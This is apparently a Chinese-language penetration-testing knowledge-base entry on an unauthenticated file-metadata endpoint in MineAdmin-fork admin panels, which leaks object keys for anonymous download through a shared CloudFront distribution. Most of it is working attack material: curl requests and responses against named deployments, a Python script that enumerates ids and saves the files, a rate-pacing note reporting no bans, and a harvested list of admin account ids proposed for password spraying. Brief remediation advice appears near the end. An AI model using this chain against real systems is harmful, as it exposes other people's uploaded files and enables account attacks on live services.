# MineAdmin 分叉后台 getFileInfoById 未授权元数据枚举 → 共享 CloudFront 直链任意文件下载

> **2026-11-05 修正**：本条早期版本（finding 925）只做到元数据枚举，并据「downloadById 回 500 /
> 直拼源站路径 404」下了「元数据泄露 ≠ 文件可读」的结论。finding 927 复测证明该结论**错误**：
> 文件的真实落点是 S3 经 CloudFront 分发（`storage_mode=7`），用元数据里的 `url` 拼上 CloudFront
> 基址即可无凭据下载内容。第 5 节为新增，旧「不可读」判据已作废。
> **2026-11-05 增补（finding 949）**：同一 MineAdmin 分叉集群里 p2-admin / p4-admin 同样是独立 DB、
> 同样未授权，且共用同一 CloudFront 分发；但 p3/p6 强制 token、p5/p7/p8 文件表为空 —— 见第 9 节。

## 0. 一句话

该类后台把「文件元数据族」接口放进了鉴权白名单：**不带任何 Cookie / Authorization / TOTP**，
`GET /api/system/getFileInfoById?id=<自增 id>` 就返回完整文件记录；其中 `storage_mode=7` 映射到 S3，
前端把这个模式的基址硬编码为同一个 CloudFront 分发域名，于是
`GET https://<tenant>.cloudfront.net/<data.url>` 匿名 200 直出文件本体。
该分发**不开放 ListBucket**（根与所有前缀 403），所以路径是「枚举 id 拿到 key → 按已知 key 直读」，
不是整桶列目录。

## 1. 前置条件

- 目标后台在线（MineAdmin 分叉，Vue 3 SPA，通常 Cloudflare 前置）。
- 不需要任何账号、会话、签名头。
- 目标使用 S3 存储（`storage_mode=7`）且前端存储基址指向可公网访问的 CloudFront 分发；
  其它存储模式（OSS/COS/QINIU/MINIO/FTP/LOCAL）需换各自基址，判定逻辑相同。
- 同一集群里各部署的鉴权口径**不同**，先做第 9 节的基线，别假设「同产品 = 同配置」。

## 2. 端点与存储基址发现（都在主 bundle 里）

```bash
H='p1-admin.<target-domain>'
curl -sk --noproxy '*' "https://$H/" -o index.html
# 取 <script src="/assets/index-*.js"> 后下载 bundle（本环境约 7.5MB）
```

```bash
# 1) API 清单
grep -o 'url:"[^"]*"' index-*.js | sort -u | grep '/api/system/'

# 2) 存储模式映射（本环境真实片段）
#    Xr.attachUrl=(t,e="LOCAL")=>boe.storage[e]+t
#    dmo={LOCAL:"https://<tenant>.cloudfront.net", ..., S3:"https://<tenant>.cloudfront.net"}
#    fmo={1:LOCAL,2:OSS,3:QINIU,4:COS,5:FTP,6:MEMORY,7:S3,8:MINIO}
grep -oE '(LOCAL|S3|OSS|COS|QINIU|MINIO)[:=]"?https?://[^",}]*' index-*.js | sort -u
```

要点：`storage_mode` 的整数值要查 `fmo` 映射表；`url` 已是带前导 `/` 的相对路径，
直链 = `storage[fmo[storage_mode]] + url`。本环境 `ddhp34p0t73zc.cloudfront.net` 同时承载
`/dev/p1/`、`/dev/p2/`、`/dev/p4/` 等多套部署的前缀。

## 3. 鉴权基线（证明是「白名单缺陷」而不是「全站裸奔」）

```bash
curl -sk --noproxy '*' "https://$H/api/system/getAllFiles" -H 'User-Agent: Mozilla/5.0'
```

```http
HTTP/1.1 401
Content-Length: 166
{"requestId":"…","path":"/system/getAllFiles","success":false,
 "message":"用户异常或未登录，请重新登录","code":1001}
```

补测：空 `Authorization: Bearer `、非法 Bearer、同平台游客 token 全部仍是 401 `code 1001`
—— 说明该命名空间确实有鉴权，只是文件族被放行。

## 4. 命中请求：零凭据读完整元数据

```bash
curl -sk --noproxy '*' "https://$H/api/system/getFileInfoById?id=1" -H 'User-Agent: Mozilla/5.0'
```

```http
HTTP/1.1 200
Content-Length: 604
{"requestId":"…","path":"/system/getFileInfoById","success":true,"message":"请求成功","code":200,
 "data":{
   "id":1,
   "storage_mode":7,
   "origin_name":"dating_cs_icon_default_1.png",
   "object_name":"953346875825311744.png",
   "hash":"63a2180887b57d288c63eb6fef207703",
   "mime_type":"image/png",
   "storage_path":"/dev/p1/uploadfile/20260901",
   "suffix":"png",
   "size_byte":8174,
   "url":"/dev/p1/uploadfile/20260901/953346875825311744.png",
   "created_by":22,
   "created_at":"2026-09-01 15:10:07"
 }}
```

| 字段 | 用途 |
|---|---|
| `created_by` | 后台用户 id（可作弱口令/IDOR/越权的账号面） |
| `origin_name` | 上传者客户端原始文件名（业务线索、内部命名规范） |
| `storage_path` / `url` / `object_name` | 内部存储布局与日期分区，也是**下载用的完整 key** |
| `hash` / `size_byte` / `mime_type` | 下载校验三件套（ETag / 长度 / 类型） |
| `created_at` | 上传时间线（后台活跃度与操作批次） |

## 5. 从元数据到文件内容（核心）

### 5.1 拼直链

`data.url` 就是对象 key（已含前导 `/`），前面拼 `storage_mode=7` 对应的 S3 基址：

```bash
CF='https://<tenant>.cloudfront.net'    # 来自 bundle 的 S3 基址
P='/dev/p1/uploadfile/20260901/953346875825311744.png'   # 取自 data.url
curl -sk --noproxy '*' -D - -o out.bin "$CF$P"
```

```http
HTTP/1.1 200 OK
Content-Type: image/png
Content-Length: 8174
Server: AmazonS3
ETag: "63a2180887b57d288c63eb6fef207703"
```

本地校验：`head -c 8 out.bin | xxd` → `89 50 4e 47 0d 0a 1a 0a`（PNG magic）；
`ETag` 去引号后与元数据 `hash` 完全一致，`Content-Length` 与 `size_byte` 完全一致。
**两条同时成立即可判定下载的就是元数据指向的那个对象，不是同路径的别的文件。**

### 5.2 跨用户对象同样可读

`id=100`（`created_by=286`，与 id=1 不同上传者）的
`/dev/p1/uploadfile/20261027/973622255597531136.png` → 200、88653B、`image/png`、
`ETag "e95ed38db710f6089a1e30c1217ac0d7"` = 元数据 `hash`。
说明泄露面覆盖**全站所有后台用户上传的文件**，不是单租户/单目录。

### 5.3 为什么不是「整桶列举」

对照请求（全部 403，`<Code>AccessDenied</Code>`，无 `ListBucketResult`）：

```
GET /                                    → 403 111B
GET /dev/                                → 403 111B
GET /dev/p1/                             → 403 111B
GET /dev/p1/uploadfile/                  → 403 111B
GET /dev/p1/uploadfile/20260901/         → 403 111B
GET /dev/p1/abPack/                      → 403 111B
```

所以不要在前缀上做目录爆破；价值来自**用未授权元数据接口把 key 枚举出来**，再按需直读。
（与知识库「对象存储未授权列举判定」条目互补：前缀 403 ≠ 对象不可读。）

### 5.4 源站路径 404 是正常现象

后台自身的 `/uploadfile/...`、`/storage/dev/p1/...` 均 404（nginx/1.31.8）——
文件不在 web 根，由 S3/CloudFront 托管。**不能据此判定「文件不可读」**。

## 6. id 枚举 + 直链下载脚本

```python
#!/usr/bin/env python3
# MineAdmin 分叉: 未授权元数据枚举 -> CloudFront 直链下载
# 仅用于授权测试；默认 HEAD 校验，确认 ETag==hash 后再落盘。
import requests, sys, time

ADMIN = "https://p2-admin.example.com"        # 目标后台
CF    = "https://<tenant>.cloudfront.net"     # storage_mode=7 的 S3 基址（从 bundle 取）
UA    = "Mozilla/5.0"

s = requests.Session()
s.headers.update({"User-Agent": UA})
s.verify = False

for i in range(1, 501):
    try:
        r = s.get(f"{ADMIN}/api/system/getFileInfoById", params={"id": i}, timeout=20)
    except Exception as e:
        print(i, "ERR", e); continue
    if r.status_code != 200:
        continue
    try:
        d = (r.json() or {}).get("data")
    except ValueError:
        continue
    if not d or not isinstance(d, dict):   # data:[] / null -> id 不存在
        continue

    mode = d.get("storage_mode")
    if mode != 7:                   # 只有 7=S3 走 CloudFront
        print(i, "mode", mode, d.get("origin_name"))
        continue

    url = d["url"]
    h = s.head(CF + url, timeout=20, allow_redirects=True)
    etag = (h.headers.get("ETag") or "").strip('"')
    ok = (h.status_code == 200
          and etag == d.get("hash")
          and h.headers.get("Content-Length") == str(d.get("size_byte")))
    print(i, h.status_code, d.get("size_byte"), h.headers.get("Content-Length"),
          etag, d.get("hash"), "HIT" if ok else "", d.get("origin_name"))
    if ok:
        body = s.get(CF + url, timeout=30).content
        fn = f"dl_{i}_{d.get('object_name')}"
        open(fn, "wb").write(body)
        print("  saved", fn, len(body))
    time.sleep(0.6)
```

## 7. 失败排查

| 现象 | 原因 |
|---|---|
| 前缀 GET 全部 403 AccessDenied | 正常，无 ListBucket；必须用完整 object key，别做目录爆破 |
| 源站 `/uploadfile/...`、`/storage/...` 404 | 正常，文件在 S3/CloudFront，不在 web 根 |
| `downloadById` / `getFileInfoByHash` 回 500 `File must be readable.` | 该节点本地无文件；改走 CloudFront 直链 |
| 直链 403 AccessDenied / 404 NoSuchKey | key 拼错（漏前导 `/`、用了 `storage_path` 而非完整 `url`）、对象已删、或分发换了域名（回 bundle 重取） |
| 200 但 ETag ≠ hash | 命中了同路径的旧版本/别的对象，或该对象是多段上传（ETag 带 `-<n>` 后缀，则改比 size+magic） |
| 526 / 超时 | 本机 DNS fake-IP 或走了代理 → `--noproxy '*'`，必要时 `--resolve <H>:443:<真实IP>` |
| 全部 401 `code 1001` | 目标不是该版本，或只白名单了部分接口；回 bundle 核对 API 前缀（可能是 `/admin-api` 或多租户子域） |
| 200 但 `data:[]` | 两种含义：id 不存在，或该部署文件表为空（见第 9 节），需先用 id=1 基线区分 |
| 500 `{"code":500,"message":"A token is required"}` | 该部署把文件族接口强制校验 token（如 p3/p6）——本条不适用，换部署 |

## 8. 影响与后续

- 无凭据获取：全量上传文件清单元数据 + **文件本体**（图片/附件），含其他后台用户上传内容。
- 对「后台权限」：`created_by` 汇总成账号 id 字典（本环境 p2/p4 合并得到 1/44/47/59/123/131/136/219/264/287/295/296/299），配合登录接口做口令喷洒/锁定策略探测；`created_at` 判断值守时段；附件内容可能含个人信息、内部文档、导入模板等二次情报。
- 对「服务器权限」：本身不推进；若附件里出现配置/备份/密钥类文件，可作横向跳板。
- 修复建议：`getFileInfoById` 纳入鉴权、加对象归属校验；CloudFront 对 `/dev/p*/uploadfile/*` 使用签名 URL / OAC + 私有桶。

## 9. 多部署横向矩阵：白名单按部署放行，不是全站裸奔（2026-11-05 finding 949 增补）

同一 MineAdmin 分叉集群（8 套部署、各自独立 DB），同一接口路径、同一 S3/CloudFront 基址
`https://ddhp34p0t73zc.cloudfront.net`（前缀 `/dev/p<k>/…`），但鉴权口径**不一致**：

| 部署 | `GET /api/system/getFileInfoById?id=1` | 判读 |
|---|---|---|
| p1-admin | 200 + data（id=1/2/3/100 有值） | 文件族白名单放行，可枚举可下载 |
| p2-admin | 200 + data（id=1..6 有值，7..30 全 `data:[]`） | 放行；表尾仅 6 条 |
| p3-admin | 500 `{"code":500,"message":"A token is required"}` | 强制 token，更严，不可打 |
| p4-admin | 200 + data（id=1..55 全有值，均图片） | 放行；另一套独立 DB，全表可遍历 |
| p5 / p7 / p8-admin | 200 `{"code":200,"data":[]}` | 接口可达但文件表为空，不能判定为漏洞 |
| p6-admin | 500 `A token is required` | 同 p3 |

判据与操作要点：

- **必须逐部署跑一次 id=1 基线**再决定投入：同集群 ≠ 同配置。
- `data` 为对象 = 命中；`data:[]` = id 不存在或表为空；500 `A token is required` = 该部署未放行。
  若需区分「id 不存在」与「表为空」，看 id=1 的返回即可。
- p2 / p4 的 `storage_mode=7` 同样指向 `ddhp34p0t73zc.cloudfront.net`：
  - p2：`url=/dev/p2/uploadfile/20260914/958036482721972224.png`，`size_byte=96159`，`created_by=44`；
    无凭据 GET 该直链 → 200、`Content-Length: 96159`、body 首字节 `89 50 4E 47`。
  - p4：`url=/dev/p4/uploadfile/20260901/953347393120776192.jpg`，`size_byte=32275`，`created_by=296`；
    无凭据 GET → 200、`Content-Length: 32275`、JPEG magic。
- 长度与 `size_byte` 完全一致 = 读到的就是元数据指向的对象。
- `created_by` 跨部署汇总 = 后台账号 id 字典（本环境 1/44/47/59/123/131/136/219/264/287/295/296/299）。
- 枚举节奏：p4 的 id=1..55 为连续自增，串行 ≥3s/请求；共 140 发未见封禁。